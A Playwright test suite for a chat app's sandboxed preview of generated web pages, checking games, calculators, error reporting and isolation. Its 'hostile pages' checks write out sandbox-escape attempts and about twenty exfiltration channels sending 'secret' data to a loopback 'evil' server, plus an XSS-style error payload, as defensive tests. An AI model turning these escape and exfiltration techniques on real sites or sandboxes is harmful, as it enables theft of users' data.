// Runs generated pages in the preview: games, tools, combined files, errors and hostile pages.
// Everything stays on loopback. Run from xeroyo-ai with: node tests/preview.cjs
const {chromium}=require('playwright'),assert=require('node:assert/strict'),crypto=require('node:crypto');
const http=require('node:http'),net=require('node:net'),dgram=require('node:dgram'),fs=require('node:fs'),path=require('node:path'),{once}=require('node:events');
const types={'.js':'text/javascript','.html':'text/html','.css':'text/css','.png':'image/png','.jpg':'image/jpeg','.woff2':'font/woff2'};
let controlPage='';
const web=http.createServer((req,res)=>{
  if(req.url==='/control'){res.setHeader('Content-Type','text/html');return res.end(controlPage);}
  const root=path.resolve('app'),file=path.resolve(root,'.'+(req.url==='/'?'/index.html':req.url.split('?')[0]));
  if(!file.startsWith(root+path.sep)||!fs.statSync(file,{throwIfNoEntry:false})?.isFile()){res.writeHead(404);return res.end();}
  res.setHeader('Content-Type',types[path.extname(file)]||'application/octet-stream');fs.createReadStream(file).pipe(res);
});
// The attacker's server. It counts bare connections too, so a preconnect is noticed.
let hits=[],connections=0,packets=0;
const sink=http.createServer((req,res)=>{hits.push(req.url);res.writeHead(200,{'Access-Control-Allow-Origin':'*'});res.end('ok');});
sink.on('connection',()=>connections++);
const stun=dgram.createSocket('udp4');stun.on('message',()=>packets++);
let failed=0,browser;const port=8757+Number((process.env.PART||'1').split('/')[0])+(process.env.PART?20:0),site='http://127.0.0.1:'+port,errors=[];
// PART=1/3 runs every third check, so the suite can be split over several processes.
const [part,parts]=(process.env.PART||'1/1').split('/').map(Number);let turn=0;
async function check(name,run){
  if(process.env.ONLY&&!name.includes(process.env.ONLY))return;
  // Reload goes on with the game of the check before it.
  if((name.startsWith('Reload starts')?turn-1:turn++)%parts!==part-1&&!name.startsWith('No page errors'))return;
  try{await run();console.log('PASS',name);}
  catch(e){failed++;console.log('FAIL',name,'\n    ',String(e.message).slice(0,900),e.stack?.split('\n').find(x=>x.includes('preview.cjs')));}
}
const wait=ms=>new Promise(r=>setTimeout(r,ms));
const fence=(lang,code)=>'```'+lang+'\n'+code+'\n```\n';
async function listen(server,port){
  for(let i=0;;i++){
    server.listen(port,'127.0.0.1');
    try{return await once(server,'listening');}
    catch(e){if(e.code!=='EADDRINUSE'||i>60)throw e;await wait(2000);}
  }
}
(async()=>{
  await listen(web,port);await listen(sink,0);stun.bind(0,'127.0.0.1');await once(stun,'listening');
  const evil='http://127.0.0.1:'+sink.address().port,stunUrl='stun:127.0.0.1:'+stun.address().port;
  browser=await chromium.launch({executablePath:process.env.XEROYO_CHROME||undefined,args:['--use-fake-device-for-media-stream']});
  let reply='';
  async function open(options={}){
    const context=await browser.newContext({viewport:{width:1300,height:860},reducedMotion:'reduce',...options});
    const p=await context.newPage();p.setDefaultTimeout(8000);
    // Generated pages may fail. Only errors of the app itself count here.
    await p.exposeFunction('appError',text=>errors.push(text));
    await p.exposeFunction('nextReply',()=>reply);
    await p.addInitScript(()=>{
      if(top!==self)return;
      addEventListener('error',e=>window.appError(e.message));addEventListener('unhandledrejection',e=>window.appError(String(e.reason)));
      const real=window.fetch;
      window.fetch=async(url,init)=>String(url).startsWith('https://ai-gateway.kilo.ai/')?
        new Response(JSON.stringify({choices:[{message:{content:/I ran this page/.test(init.body)?'I would rather not.':await window.nextReply()}}]}),{headers:{'content-type':'application/json'}}):real(url,init);
    });
    await p.goto(site);await p.waitForSelector('#authForm:visible');
    const password=crypto.randomUUID();
    await p.fill('#email','studio@example.org');await p.fill('#username','Studio');
    await p.fill('#password',password);await p.fill('#repeatPassword',password);
    await p.click('#enterBtn');await p.waitForSelector('#app:visible');
    return p;
  }
  async function ask(p,text){
    reply=text;await p.evaluate(()=>{if(!document.getElementById('preview').hidden)document.getElementById('previewClose').click();});
    const n=await p.locator('.assistant').count();
    await p.fill('#input','Build the page');await p.click('#sendBtn');
    await p.waitForFunction(n=>document.querySelectorAll('.assistant').length>n&&!document.getElementById('sendBtn').hidden,n);
    await p.waitForSelector('#sendBtn:visible');
  }
  const frameOf=async p=>(await p.waitForSelector('#previewFrame')).contentFrame();
  async function run(p,text,ready){
    await ask(p,text);await p.locator('.assistant').last().locator('.preview-btn').first().click();
    const f=p.frameLocator('#previewFrame');if(ready)await f.locator(ready).first().waitFor({state:'attached'});
    return f;
  }
  const issues=p=>p.locator('#previewIssueList').innerText();
  const p=await open({permissions:['microphone','clipboard-read']});

  await check('A canvas game runs, has the keyboard at once and keeps its high score',async()=>{
    const f=await run(p,'Here is the game.\n'+fence('html',`<!DOCTYPE html><html><head><style>body{margin:0}</style></head><body><canvas id="c" width="300" height="200"></canvas><p id="s"></p>
<script>
const ctx=document.getElementById('c').getContext('2d');let x=10,frames=0,best=+(localStorage.getItem('best')||0);
document.addEventListener('keydown',e=>{if(e.key==='ArrowRight')x+=20;if(e.key==='r'){localStorage.setItem('best',x);alert('GAME OVER');document.location.reload();}});
function loop(){frames++;ctx.fillStyle='#fff';ctx.fillRect(0,0,300,200);ctx.fillStyle='#f00';ctx.fillRect(x,50,20,20);
document.getElementById('s').textContent='x='+x+' best='+best+' run='+(frames>3);requestAnimationFrame(loop);}
loop();
</script></body></html>`),'#s');
    assert.equal((await p.locator('.assistant .preview-btn').last().innerText()).trim(),'Run');
    await f.getByText('x=10 best=0 run=true').waitFor();
    // No click: the frame must already have the keyboard.
    await p.keyboard.press('ArrowRight');await p.keyboard.press('ArrowRight');
    await f.getByText('x=50 best=0').waitFor();
    const pixel=await f.locator('#c').evaluate(c=>[...c.getContext('2d').getImageData(60,60,1,1).data]);
    assert.deepEqual(pixel,[255,0,0,255]);
    assert.equal(await f.locator('body').evaluate(()=>document.compatMode),'CSS1Compat');
    await p.keyboard.press('r');await f.getByText('x=10 best=50').waitFor();
    assert.equal(await p.isVisible('#previewIssues'),false);
  });

  await check('Reload starts the page again and Close ends it',async()=>{
    const f=p.frameLocator('#previewFrame');
    await p.keyboard.press('ArrowRight');await f.getByText('x=30').waitFor();
    await p.click('#previewReload');await f.getByText('x=10 best=50').waitFor();
    await p.keyboard.press('ArrowRight');await f.getByText('x=30').waitFor();
    await p.click('#previewClose');assert.equal(await p.isVisible('#preview'),false);
    assert.equal(await p.getAttribute('#previewFrame','src'),null);
    assert.equal(p.frames().some(x=>x.url().includes('preview-frame')),false);
    // Opening it again starts without the saved score.
    await p.locator('.assistant .preview-btn').last().click();await f.getByText('x=10 best=0').waitFor();
  });

  await check('A calculator works with clicks, eval, inline handlers and a form',async()=>{
    const f=await run(p,fence('html',`<!DOCTYPE html><html><body><input id="d" readonly>${[...'789+4'].map(x=>`<button onclick="d.value+='${x}'">${x}</button>`).join('')}
<button id="eq" onclick="d.value=eval(d.value)">=</button>
<form id="f"><input id="todo"><button>Add</button></form><ul id="list"></ul>
<script>document.getElementById('f').addEventListener('submit',e=>{e.preventDefault();list.innerHTML+='<li>'+todo.value+'</li>';});</script></body></html>`),'#d');
    for(const x of ['7','8','+','4'])await f.getByRole('button',{name:x,exact:true}).click();
    await f.locator('#eq').click();assert.equal(await f.locator('#d').inputValue(),'82');
    await f.locator('#todo').fill('Milk');await f.getByRole('button',{name:'Add'}).click();
    assert.equal(await f.locator('li').innerText(),'Milk');assert.equal(await p.isVisible('#previewIssues'),false);
  });

  const three=[fence('html','<!DOCTYPE html><html><head><link rel="stylesheet" href="style.css"><script src="script.js" defer></script></head><body><button id="go">0</button></body></html>'),
    fence('css','#go{color:rgb(1, 2, 3)}'),
    fence('javascript',"const go=document.getElementById('go');let n=0;go.onclick=()=>{go.textContent=++n;};const tag='</script>';go.title=tag;")];
  await check('Separate HTML, CSS and JavaScript blocks become one page, also in the download',async()=>{
    const f=await run(p,three.join('\nNext file:\n'),'#go');
    await f.locator('#go').click();await f.locator('#go').click();
    assert.equal(await f.locator('#go').innerText(),'2');
    assert.equal(await f.locator('#go').evaluate(x=>getComputedStyle(x).color),'rgb(1, 2, 3)');
    assert.equal(await f.locator('#go').getAttribute('title'),'</script>');
    const [d]=await Promise.all([p.waitForEvent('download'),p.click('#previewDownload')]);
    const text=fs.readFileSync(await d.path(),'utf8');
    assert.match(text,/let n=0/);assert.match(text,/rgb\(1, 2, 3\)/);assert.doesNotMatch(text,/script\.js|style\.css/);
  });
  await check('Blocks without references are added, and an excerpt is not added to a complete page',async()=>{
    let f=await run(p,fence('css','h1{color:rgb(4, 5, 6)}')+fence('html','<h1 id="t">Old</h1>')+fence('js',"document.getElementById('t').textContent='New'"),'#t');
    await f.getByText('New').waitFor();assert.equal(await f.locator('#t').evaluate(x=>getComputedStyle(x).color),'rgb(4, 5, 6)');
    f=await run(p,fence('html','<!DOCTYPE html><html><body><p id="t"></p><script>const speed=1;t.textContent="speed "+speed;</script></body></html>')+'To go faster:\n'+fence('js','const speed=9;t.textContent="speed "+speed;'),'#t');
    await f.getByText('speed 1').waitFor();await wait(200);assert.equal(await p.isVisible('#previewIssues'),false);
    f=await run(p,fence('','<!DOCTYPE html>\n<html><body><b id="t">No language</b></body></html>'),'#t');
    assert.equal(await f.locator('#t').innerText(),'No language');
  });

  await check('Runtime errors are shown as plain text and can be dismissed',async()=>{
    await run(p,fence('html',`<!DOCTYPE html><html><body><p id="t">Page</p><script src="https://cdn.example.org/three.js"></script>
<script>function EXPECTED(){missingThing.start();}setTimeout(EXPECTED);
setTimeout(()=>{throw Error('EXPECTED <img src=x onerror=window.pwned=1>')},50);Promise.reject(Error('EXPECTED promise'));</script></body></html>`),'#t');
    await p.waitForFunction(()=>document.getElementById('previewIssueList').children.length>=4);
    const text=await issues(p);
    assert.match(text,/missingThing is not defined/);assert.match(text,/EXPECTED promise/);
    assert.match(text,/did not load cdn\.example\.org/);assert.match(text,/<img src=x/);
    assert.equal(await p.locator('#previewIssues img').count(),0);assert.equal(await p.evaluate(()=>window.pwned),undefined);
    await p.click('#previewIssuesClose');assert.equal(await p.isVisible('#previewIssues'),false);
  });

  await check('Pop-up questions cannot lock the app',async()=>{
    const f=await run(p,fence('html',`<p id="t">Quiz</p><script>window.kinds=[confirm('Again?'),prompt('Name?','Sam'),prompt('Age?')];
setTimeout(()=>{while(confirm('EXPECTED loop'));});</script>`),'#t');
    await p.waitForFunction(()=>/again and again/.test(document.getElementById('previewIssueList').textContent));
    assert.deepEqual(await f.locator('body').evaluate(()=>window.kinds),[true,'Sam',null]);
  });

  await check('Only the preview frame can report, and the frame file refuses to run elsewhere',async()=>{
    await run(p,fence('html','<p id="t">Quiet</p>'),'#t');
    const before=await p.evaluate(async()=>{
      // A second sandboxed frame says that it is ready. It must get no page.
      const f=document.createElement('iframe');f.setAttribute('sandbox','allow-scripts');f.src='preview-frame.html?other';
      let said=false;addEventListener('message',e=>{if(e.source===f.contentWindow)said=true;});
      document.body.append(f);await new Promise(r=>setTimeout(r,700));return said;
    });
    assert.equal(before,true,'the other frame did send its message');
    const other=p.frames().find(x=>x.url().endsWith('?other'));
    assert.equal(await other.evaluate(()=>document.body.innerText.trim()),'');
    await p.evaluate(()=>document.querySelector('iframe[src$=other]').remove());
    await p.evaluate(()=>{window.postMessage({issue:'forged',xeroyoPreview:'ready'},'*');});await wait(100);
    assert.equal(await p.isVisible('#previewIssues'),false);
    const direct=await p.context().newPage();await direct.goto(site+'/preview-frame.html');
    await direct.evaluate(()=>{const c=new MessageChannel();window.postMessage({html:'<p>ran</p>'},'*',[c.port2]);});await wait(100);
    assert.doesNotMatch(await direct.evaluate(()=>document.documentElement.innerText),/ran/);await direct.close();
  });

  await check('The hidden page check reports load and errors, and leaves no trace',async()=>{
    await p.click('#previewClose');await p.focus('#input');
    const test=(html,ms)=>p.evaluate(async([html,ms])=>{
      const {testPage}=await import('./preview.js'),t=performance.now(),before=document.activeElement.id;
      const wait=testPage(html,ms);let stolen=false,seen=null;
      const timer=setInterval(()=>{if(document.activeElement.id!==before)stolen=true;seen??=document.querySelector('iframe[title="Page check"]')?.sandbox.value;},30);
      const r=await wait;clearInterval(timer);
      return {...r,stolen,seen,time:performance.now()-t,frames:document.querySelectorAll('iframe').length};
    },[html,ms]);
    const good=await test(`<!DOCTYPE html><canvas id="c"></canvas><input autofocus id="i"><script>c.getContext('2d').fillRect(0,0,9,9);i.focus();window.focus();
let n=0;(function f(){n++;requestAnimationFrame(f)})();setTimeout(()=>{if(n<10)throw Error('animation paused '+n)},1000);localStorage.setItem('a',1);</script>`);
    assert.deepEqual([good.ok,good.loaded,good.errors,good.stolen,good.seen,good.frames],[true,true,[],false,'allow-scripts allow-forms',1],JSON.stringify(good));
    assert.ok(good.time>1400&&good.time<4000,String(good.time));
    const bad=await test('<p>x</p><script>let a=;</script><script>setTimeout(()=>gone(),900)</script><script src="https://cdn.example.org/x.js"></script>');
    assert.equal(bad.ok,false);assert.equal(bad.loaded,true);assert.match(bad.errors.join('|'),/SyntaxError/);
    assert.match(bad.errors.join('|'),/gone is not defined/);assert.match(bad.errors.join('|'),/cdn\.example\.org/);
    const left=await test("<p>x</p><script>setTimeout(()=>{location.href='"+evil+"/check'},200)</script>");
    assert.deepEqual([left.ok,left.loaded],[false,false]);assert.match(left.errors.join(),/left the preview/);assert.deepEqual(hits,[]);
    const stuck=await test('<p>x</p><script>setTimeout(()=>{for(;;);},200)</script>');
    assert.deepEqual([stuck.ok,stuck.loaded,stuck.frames],[false,false,1]);assert.match(stuck.errors.join(),/got stuck/);
    // Two at once stay apart, and the visible preview keeps running.
    const f=await run(p,fence('html','<p id="t">Visible</p>'),'#t');
    const both=await p.evaluate(async()=>{const {testPage}=await import('./preview.js');return Promise.all([testPage('<script>one()</script>',400),testPage('<p>fine</p>',400)]);});
    assert.match(both[0].errors.join(),/one is not defined/);assert.deepEqual(both[1],{ok:true,loaded:true,errors:[]});
    assert.equal(await f.locator('#t').innerText(),'Visible');assert.equal(await p.isVisible('#previewIssues'),false);
  });

  // ------------------------------------------------------------ hostile pages
  await check('The frame is isolated: no app page, storage, keys or native bridge',async()=>{
    await p.evaluate(()=>{window.xeroyoDesktop={secret:'bridge'};localStorage.setItem('probe','app secret');});
    const f=await run(p,fence('html',`<p id="t">Hostile</p><script>
const out=window.out={};const attempt=(name,fn)=>{try{const v=fn();out[name]='GOT '+String(v);}catch(e){out[name]='blocked '+e.name;}};
attempt('parentDom',()=>parent.document.body.innerHTML);attempt('topDom',()=>top.document.title);
attempt('frameElement',()=>frameElement&&frameElement.ownerDocument.title);
attempt('parentStorage',()=>parent.localStorage.getItem('probe'));attempt('parentIdb',()=>parent.indexedDB);
attempt('parentBridge',()=>parent.xeroyoDesktop.secret);attempt('ownBridge',()=>window.xeroyoDesktop);
attempt('realStorage',()=>Object.getOwnPropertyDescriptor(Window.prototype,'localStorage')?.get.call(window));
attempt('shim',()=>localStorage.getItem('probe'));
attempt('nativeStorage',()=>{delete window.localStorage;return window.localStorage.getItem('probe');});
attempt('idb',()=>indexedDB.open('xeroyo'));attempt('cookieStore',()=>Object.getOwnPropertyDescriptor(Document.prototype,'cookie').get.call(document));
attempt('serviceWorker',()=>navigator.serviceWorker.controller);
attempt('origin',()=>self.origin);attempt('popup',()=>window.open('${evil}/popup'));attempt('popupTop',()=>window.open('${evil}/popup-top','_top'));
attempt('popupParent',()=>window.open('${evil}/popup-parent','_parent'));
attempt('topNav',()=>{top.location='${evil}/top';return 'sent';});attempt('topHref',()=>{top.location.href='${evil}/top';return 'sent';});
attempt('parentReplace',()=>{parent.location.replace('${evil}/parent');return 'sent';});
name='settingsLeak';
const a=document.createElement('a');a.href='${evil}/anchor';a.target='_top';document.body.append(a);attempt('anchorTop',()=>{a.click();return 'clicked';});
const b=document.createElement('a');b.href='${evil}/blank';b.target='_blank';document.body.append(b);attempt('anchorBlank',()=>{b.click();return 'clicked';});
const g=document.createElement('form');g.action='${evil}/form';g.target='_top';document.body.append(g);attempt('formTop',()=>{g.submit();return 'submitted';});
Promise.allSettled([navigator.mediaDevices?.getUserMedia({audio:true}),navigator.clipboard?.readText()]).then(r=>{out.media=r[0].status+' '+(r[0].reason?.name||r[0].value);out.clipboard=r[1].status+' '+(r[1].reason?.name||r[1].value);out.done=true;});
</script>`),'#t');
    const frame=await frameOf(p);await frame.waitForFunction(()=>window.out.done);
    const out=await frame.evaluate(()=>window.out);
    if(process.env.SHOW)console.log(out);
    for(const x of ['parentDom','topDom','parentStorage','parentIdb','parentBridge','nativeStorage','idb','cookieStore','topNav','topHref','parentReplace'])
      assert.match(out[x]||'not attempted',/^blocked (SecurityError|TypeError)/,x+': '+out[x]);
    assert.equal(out.frameElement,'GOT null');assert.equal(out.ownBridge,'GOT undefined');assert.equal(out.shim,'GOT null');
    assert.match(out.realStorage,/^(GOT undefined|blocked)/);assert.equal(out.origin,'GOT null');
    assert.match(out.popup,/GOT null|blocked/);assert.match(out.popupTop,/GOT null|blocked/);assert.match(out.popupParent,/GOT null|blocked/);
    assert.match(out.serviceWorker,/blocked|GOT (null|undefined)/);
    assert.equal(out.anchorTop,'GOT clicked');assert.equal(out.anchorBlank,'GOT clicked');assert.equal(out.formTop,'GOT submitted');
    assert.match(out.media,/^rejected (NotAllowed|Security)Error/);assert.equal(out.clipboard,'rejected NotAllowedError');
    await wait(400);
    assert.equal(p.url(),site+'/');assert.equal(p.context().pages().length,1);assert.deepEqual(hits,[]);
    assert.equal(await p.evaluate(()=>typeof window.settingsLeak),'undefined');
    assert.equal(await p.evaluate(()=>localStorage.getItem('probe')),'app secret');
    const box=await p.evaluate(()=>[...document.getElementById('previewFrame').sandbox].sort().join(' '));
    assert.equal(box,'allow-forms allow-scripts');
  });

  // Every way out that we know. The control runs the same code on a normal page to prove that each one works.
  const ways=`
const tried=window.tried=[],go=(name,fn)=>{tried.push(name);try{Promise.resolve(fn(name)).catch(()=>{});}catch{}};
const at=n=>'${evil}/'+n+'?d=secret',el=(tag,props)=>{const x=document.createElement(tag);for(const k in props)x.setAttribute(k,props[k]);document.body.append(x);return x;};
go('fetch',n=>fetch(at(n),{mode:'no-cors'}));go('xhr',n=>{const x=new XMLHttpRequest();x.open('GET',at(n));x.send();});
go('beacon',n=>navigator.sendBeacon(at(n),'secret'));go('image',n=>{new Image().src=at(n);});
go('css',n=>{el('style',{}).textContent='@import "'+at(n)+'";';});go('background',n=>{document.body.style.background='url('+at(n)+')';});
go('font',n=>new FontFace('x','url('+at(n)+')').load());go('script',n=>{el('script',{src:at(n)});});
go('import',n=>import(at(n)));go('stylesheet',n=>{el('link',{rel:'stylesheet',href:at(n)});});
go('video',n=>{el('video',{src:at(n),preload:'auto'});});go('object',n=>{el('object',{data:at(n)});});
go('frame',n=>{el('iframe',{src:at(n)});});go('eventsource',n=>new EventSource(at(n)));
go('websocket',n=>new WebSocket(at(n).replace('http','ws')));
go('worker',n=>new Worker(URL.createObjectURL(new Blob(['fetch("'+at(n)+'",{mode:"no-cors"})']))));
go('srcdoc',n=>{el('iframe',{srcdoc:'<script>fetch("'+at(n)+'",{mode:"no-cors"})<\\/script><img src="'+at('srcdoc')+'">'});});
go('blobframe',n=>{el('iframe',{src:URL.createObjectURL(new Blob(['<img src="'+at(n)+'">'],{type:'text/html'}))});});
go('form',n=>{const t=el('iframe',{name:'hole'});const f=el('form',{action:at(n),target:'hole'});f.submit();});`;
  const names=[...ways.matchAll(/go\('(\w+)'/g)].map(x=>x[1]);
  await check('No request leaves the frame by any of '+names.length+' ways that work on a normal page',async()=>{
    controlPage='<!DOCTYPE html><body><script>'+ways+'</script>';
    const c=await (await browser.newContext()).newPage();hits=[];
    await c.goto(site+'/control');
    const seen=()=>new Set(hits.map(x=>x.slice(1).split('?')[0]));
    for(let i=0;i<40&&names.some(n=>!seen().has(n));i++)await wait(100);
    assert.deepEqual(names.filter(n=>!seen().has(n)&&n!=='websocket'),[],'control: these never reached the server');
    await c.context().close();await wait(200);
    hits=[];
    await run(p,fence('html','<!DOCTYPE html><html><body><p id="t">x</p><script>'+ways+'</script></body></html>'),'#t');
    const frame=await frameOf(p);await wait(1500);
    assert.deepEqual(await frame.evaluate(()=>window.tried),names,'every way was tried');
    assert.deepEqual(hits,[]);assert.match(await issues(p),/offline/);
  });

  for(const [name,code] of [
    ['location',"location.href='EVIL'"],['meta refresh',"document.head.insertAdjacentHTML('beforeend','<meta http-equiv=refresh content=\"0;url=EVIL\">')"],
    ['data: page',"location.href='data:text/html,<img src=\"EVIL\">'"],['blob: page',"location.href=URL.createObjectURL(new Blob(['<img src=\"EVIL\">'],{type:'text/html'}))"],
    ['its own policy file',"location.href='preview-frame.html?EVIL'"],
    ['form in the frame',"const f=document.createElement('form');f.action='EVIL';document.body.append(f);f.submit()"]
  ])await check('Leaving the frame through '+name+' sends nothing',async()=>{
    const js=code.replaceAll('EVIL',evil+'/self?d=secret');
    hits=[];connections=0;
    if(!/data:|blob|policy/.test(name)){
      controlPage='<!DOCTYPE html><html><head></head><body><script>'+js+'</script>';
      const c=await (await browser.newContext()).newPage();await c.goto(site+'/control').catch(()=>{});
      for(let i=0;i<30&&!hits.length;i++)await wait(100);
      assert.ok(hits.length,'control reached the server');await c.context().close();await wait(200);hits=[];connections=0;
    }
    await run(p,fence('html','<!DOCTYPE html><html><head></head><body><p id="t">x</p><script>alert("trying");setTimeout(()=>{'+js+'},300)</script></body></html>'),'#t');
    await wait(1500);
    // Chromium opens one empty connection ahead of the first navigation of a session, before it blocks it. No
    // request follows, so no page data leaves. The Windows app stops the navigation itself (desktop/main.js).
    assert.deepEqual(hits,[]);assert.ok(connections<=1,connections+' connections');assert.equal(p.url(),site+'/');
    if(name==='location')await p.waitForFunction(()=>/left the preview/.test(document.getElementById('previewIssueList').textContent));
  });

  await check('WebRTC cannot reach a server, even from a nested frame',async()=>{
    const code=`const go=w=>{w.made=0;try{const c=new w.RTCPeerConnection({iceServers:[{urls:'${stunUrl}'}]});c.createDataChannel('x');c.createOffer().then(o=>c.setLocalDescription(o));w.made=1;}catch(e){w.made=e.name;}};go(window);
const f=document.createElement('iframe');f.srcdoc='<script>('+go+')(window)<\\/script>';document.body.append(f);const d=document.createElement('div');document.body.append(d);d.attachShadow({mode:'closed'}).append(f.cloneNode());window.tried=1;`;
    controlPage='<!DOCTYPE html><body><script>'+code+'</script>';packets=0;
    const c=await (await browser.newContext()).newPage();await c.goto(site+'/control');
    for(let i=0;i<50&&!packets;i++)await wait(100);
    assert.ok(packets,'control: the STUN server was reached');await c.context().close();await wait(700);packets=0;
    await run(p,fence('html','<!DOCTYPE html><html><body><p id="t">x</p><script>'+code+'</script></body></html>'),'#t');
    const frame=await frameOf(p);await wait(1500);
    assert.equal(await frame.evaluate(()=>window.tried),1);assert.equal(await frame.evaluate(()=>window.made),'TypeError');

    assert.equal(packets,0);
  });

  await check('Links stay in the page and say so',async()=>{
    hits=[];
    const f=await run(p,fence('html',`<a id="out" href="${evil}/link">Out</a> <a id="about" href="about.html">About</a> <a id="jump" href="#end">Jump</a><p id="t">Here</p><p id="end">End</p>`),'#t');
    await f.locator('#jump').click();assert.equal(await p.isVisible('#previewIssues'),false);
    await f.locator('#about').click();await f.locator('#out').click();await f.locator('#out').click({button:'middle'});
    await p.waitForSelector('#previewIssues:visible');assert.match(await issues(p),/Links to other pages/);
    assert.equal(await f.locator('#t').innerText(),'Here');assert.deepEqual(hits,[]);assert.equal(p.context().pages().length,1);
  });

  await check('The app policy is not weaker than before',async()=>{
    const policy=await p.getAttribute('meta[http-equiv=Content-Security-Policy]','content');
    assert.match(policy,/script-src 'self';/);assert.match(policy,/frame-src 'self';/);
    assert.equal(await p.evaluate(()=>{const s=document.createElement('script');s.textContent='window.inlineRan=1';document.body.append(s);return window.inlineRan;}),undefined);
  });
  await p.context().close();

  await check('Touch works on a phone-sized screen and the page fits',async()=>{
    const m=await open({viewport:{width:390,height:844},isMobile:true,hasTouch:true,userAgent:'Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X)'});
    const f=await run(m,fence('html',`<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"></head><body><p id="t">0</p><button id="b" style="position:fixed;right:10px;bottom:10px;width:80px;height:60px">Jump</button>
<script>let n=0;b.addEventListener('touchstart',()=>t.textContent=++n);window.size=innerWidth+'x'+innerHeight;</script></body></html>`),'#t');
    await f.locator('#b').tap();await f.locator('#b').tap();
    assert.equal(await f.locator('#t').innerText(),'2');
    const box=await m.locator('#previewFrame').boundingBox();
    assert.ok(box.x<=1&&box.width>=389);assert.ok(box.y+box.height<=844&&box.height>700,JSON.stringify(box));
    for(const id of ['#previewReload','#previewDownload','#previewClose']){const b=await m.locator(id).boundingBox();assert.ok(b.x>=0&&b.x+b.width<=390,id);}
    if(process.env.SHOT)await m.screenshot({path:process.env.SHOT});
    await m.tap('#previewClose');assert.equal(await m.isVisible('#preview'),false);await m.context().close();
  });
  await check('No page errors in the app',async()=>assert.deepEqual(errors,[]));
})().catch(e=>{console.error(e);failed++;}).finally(async()=>{
  await browser?.close();for(const s of [web,sink]){s.closeAllConnections();s.close();}stun.close();
  if(failed){console.log(failed+' failed');process.exitCode=1;}else console.log('All preview checks passed');
});
